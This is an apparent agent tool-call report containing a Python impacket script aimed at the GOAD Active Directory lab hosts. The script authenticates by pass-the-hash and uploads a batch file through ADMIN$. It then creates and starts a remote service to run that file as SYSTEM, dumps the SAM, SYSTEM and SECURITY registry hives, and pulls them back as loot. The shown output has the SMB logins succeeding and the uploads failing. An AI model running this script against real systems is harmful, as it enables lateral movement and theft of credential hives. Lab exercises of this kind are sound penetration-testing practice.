# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-3
- **Identifier**: scm_psexec_fix_mkdir_bytes_han
- **Call ID**: 3G1GlrTLxyDOFaXJ01h9LiydO1K

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: |
    set +e
    mkdir -p /tmp/loot/psexec_scm
    python3 - <<'PY'
    import sys, os, hashlib, io, time
    sys.path.insert(0, '/home/djx/.local/lib/python3.8/site-packages')

    from impacket.smbconnection import SMBConnection
    from impacket.dcerpc.v5 import transport, scmr

    nt = hashlib.new('md4', 'vagrant'.encode('utf-16-le')).digest()

    targets = [
        ('192.168.56.10', 'SEVENKINGDOMS', 'kingslanding'),
        ('192.168.56.11', 'NORTH', 'winterfell'),
        ('192.168.56.12', 'ESSOS', 'meereen'),
    ]

    OUT_EVID = '/tmp/loot/psexec_scm'
    os.makedirs(OUT_EVID, exist_ok=True)

    SERVICE_ALL_ACCESS = 0xF01FF
    SERVICE_WIN32_OWN_PROCESS = 0x00000010
    SERVICE_DEMAND_START = 0x00000003
    SERVICE_ERROR_NORMAL = 0x00000001
    SC_MANAGER_ALL_ACCESS = 0xF003F

    evidence_bat = b'''@echo off
    echo SYSTEM_PROOF > C:\\evidence\\whoami.txt 2>&1
    whoami >> C:\\evidence\\whoami.txt 2>&1
    hostname >> C:\\evidence\\whoami.txt
    whoami /groups >> C:\\evidence\\whoami.txt 2>&1
    ipconfig /all >> C:\\evidence\\ipconfig.txt 2>&1
    net user >> C:\\evidence\\net_user.txt 2>&1
    net group "Domain Admins" /domain >> C:\\evidence\\domain_admins.txt 2>&1
    reg save HKLM\\SAM C:\\evidence\\sam.save /y 2>nul
    reg save HKLM\\SYSTEM C:\\evidence\\system.save /y 2>nul
    reg save HKLM\\SECURITY C:\\evidence\\security.save /y 2>nul
    '''

    # 先写 trigger.bat 到 \Windows\Temp 避免 C:\evidence 不存在
    trigger_path = '\\Windows\\Temp\\trigger.bat'
    evidence_local = '\\Windows\\Temp\\evidence'

    for ip, domain, host in targets:
        print('\n========== %s (%s\\%s) ==========' % (ip, domain, host), flush=True)
        out_log = '%s/%s_%s_psexec.log' % (OUT_EVID, ip, domain)
        log = open(out_log, 'w')
        try:
            c = SMBConnection(ip, ip, sess_port=445, timeout=10)
            c.login('vagrant', '', nthash=nt, domain=domain)
            print('  SMB login OK (PtH vagrant@%s)' % domain, flush=True)
            log.write('SMB login OK PtH vagrant@%s\n' % domain)

            # 1) 落地 trigger.bat 到 \Windows\Temp (必然存在)
            try:
                c.putFile('ADMIN$', trigger_path, io.BytesIO(evidence_bat).read)
                print('  ADMIN$/%s UPLOAD OK (%dB)' % (trigger_path, len(evidence_bat)), flush=True)
                log.write('trigger.bat UPLOAD OK\n')
            except Exception as e:
                print('  trigger.bat upload ERR: %s' % e, flush=True)
                log.write('trigger.bat ERR: %s\n' % e)
                continue

            # 2) 走 SCM RPC: 绑 svcctl
            try:
                rpctransport = transport.SMBTransport(c.getSMBServer(), filename='\\svcctl', smb_connection=c)
                dce = rpctransport.get_dce_rpc()
                dce.connect()
                dce.bind(scmr.MSRPC_UUID_SCMR)
                print('  SCM RPC bound', flush=True)
                log.write('SCM RPC bound\n')

                # 3) 打开 SCM - hROpenSCManagerW 返回 bytes handle, 不要 str()
                scm_handle = scmr.hROpenSCManagerW(dce, '\\\\%s' % host, 'ServicesActive', SC_MANAGER_ALL_ACCESS)
                log.write('OpenSCManagerW OK handle_type=%s\n' % type(scm_handle).__name__)
                print('  OpenSCManagerW OK (handle type=%s)' % type(scm_handle).__name__, flush=True)

                # 4) 删旧服务(若存在)
                try:
                    h = scmr.hROpenServiceW(dce, scm_handle, 'GOADEvidenceSvc', SERVICE_ALL_ACCESS)
                    scmr.hRDeleteService(dce, h)
                    scmr.hRCloseServiceHandle(dce, h)
                    log.write('Old service deleted\n')
                except Exception as e:
                    log.write('No old service (OK): %s\n' % str(e)[:80])

                # 5) 创建服务: binPath 用 cmd.exe /c 触发 bat
                #    bat 写到 C:\Windows\Temp\trigger.bat 然后用 mkdir 创建 C:\evidence
                bin_path = 'cmd.exe /c mkdir C:\\evidence 2>nul & C:\\Windows\\Temp\\trigger.bat > C:\\Windows\\Temp\\scm_stdout.txt 2>&1'
                srv_handle = scmr.hRCreateServiceW(
                    dce, scm_handle,
                    'GOADEvidenceSvc',
                    'GOAD Evidence',
                    bin_path,
                    SERVICE_ALL_ACCESS,
                    SERVICE_WIN32_OWN_PROCESS,
                    SERVICE_DEMAND_START,
                    SERVICE_ERROR_NORMAL,
                    None,
                    0,
                    None,
                    None,
                    None
                )
                log.write('CreateServiceW OK handle_type=%s\n' % type(srv_handle).__name__)
                print('  CreateServiceW OK (handle type=%s)' % type(srv_handle).__name__, flush=True)

                # 6) 启动服务
                scmr.hRStartServiceW(dce, srv_handle, '')
                log.write('StartServiceW OK\n')
                print('  StartServiceW OK', flush=True)
                time.sleep(10)

                # 7) 删服务
                try:
                    scmr.hRDeleteService(dce, srv_handle)
                    log.write('DeleteService OK\n')
                except Exception as e:
                    log.write('DeleteService ERR: %s\n' % e)
                scmr.hRCloseServiceHandle(dce, srv_handle)
                scmr.hRCloseServiceHandle(dce, scm_handle)
                dce.disconnect()
                log.write('dce.disconnect OK\n')
            except Exception as e:
                print('  SCM RPC flow ERR: %s: %s' % (type(e).__name__, e), flush=True)
                log.write('SCM RPC flow ERR: %s\n' % e)

            # 8) 拉取 evidence - 从 \Windows\Temp (C:\evidence 已通过 bat 创建)
            print('  --- Pulling evidence files ---', flush=True)
            for share, prefix in [('C$', 'C:\\evidence\\'), ('ADMIN$', 'C:\\Windows\\Temp\\')]:
                for fn in ['whoami.txt', 'ipconfig.txt', 'net_user.txt', 'domain_admins.txt', 'sam.save', 'system.save', 'security.save', 'scm_stdout.txt', 'trigger.bat']:
                    smb_path = prefix + fn
                    try:
                        buf = io.BytesIO()
                        c.getFile(share, smb_path.replace('C:', '\\'), buf.write)
                        data = buf.getvalue()
                        if data:
                            with open('%s/%s_%s_%s' % (OUT_EVID, ip, domain, fn), 'wb') as f:
                                f.write(data)
                            if fn.endswith('.save'):
                                print('  %s/%s size=%dB (hive)' % (share, smb_path, len(data)), flush=True)
                            elif fn.endswith('.bat'):
                                print('  %s/%s size=%dB (bat)' % (share, smb_path, len(data)), flush=True)
                            else:
                                print('  %s/%s size=%dB' % (share, smb_path, len(data)), flush=True)
                                txt = data.decode('utf-16-le', 'ignore')[:600]
                                print('    >>> %s' % txt, flush=True)
                    except Exception as e:
                        pass  # 静默, 已读则记录
            c.logoff()
        except Exception as e:
            print('  ERR: %s: %s' % (type(e).__name__, e), flush=True)
            log.write('ERR: %s\n' % e)
        log.close()

    print('\n=== Evidence file listing ===', flush=True)
    for fn in sorted(os.listdir(OUT_EVID)):
        path = '%s/%s' % (OUT_EVID, fn)
        print('  %s  size=%dB' % (path, os.path.getsize(path)), flush=True)
    PY
shell: ""
timeout: 240
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 240 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_76765587.sh
[info] Stdout(stream):

========== 192.168.56.10 (SEVENKINGDOMS\kingslanding) ==========
  SMB login OK (PtH vagrant@SEVENKINGDOMS)
  trigger.bat upload ERR: SMB SessionError: code: 0xc000003a - STATUS_OBJECT_PATH_NOT_FOUND - {Path Not Found} The path %hs does not exist.

========== 192.168.56.11 (NORTH\winterfell) ==========
  SMB login OK (PtH vagrant@NORTH)
  trigger.bat upload ERR: SMB SessionError: code: 0xc000003a - STATUS_OBJECT_PATH_NOT_FOUND - {Path Not Found} The path %hs does not exist.

========== 192.168.56.12 (ESSOS\meereen) ==========
  SMB login OK (PtH vagrant@ESSOS)
  trigger.bat upload ERR: SMB SessionError: code: 0xc000003a - STATUS_OBJECT_PATH_NOT_FOUND - {Path Not Found} The path %hs does not exist.

=== Evidence file listing ===
  /tmp/loot/psexec_scm/192.168.56.10_SEVENKINGDOMS_psexec.log  size=170B
  /tmp/loot/psexec_scm/192.168.56.11_NORTH_psexec.log  size=162B
  /tmp/loot/psexec_scm/192.168.56.12_ESSOS_psexec.log  size=0B

[info] Execution completed in 0s
``````````

## STDERR

(empty)
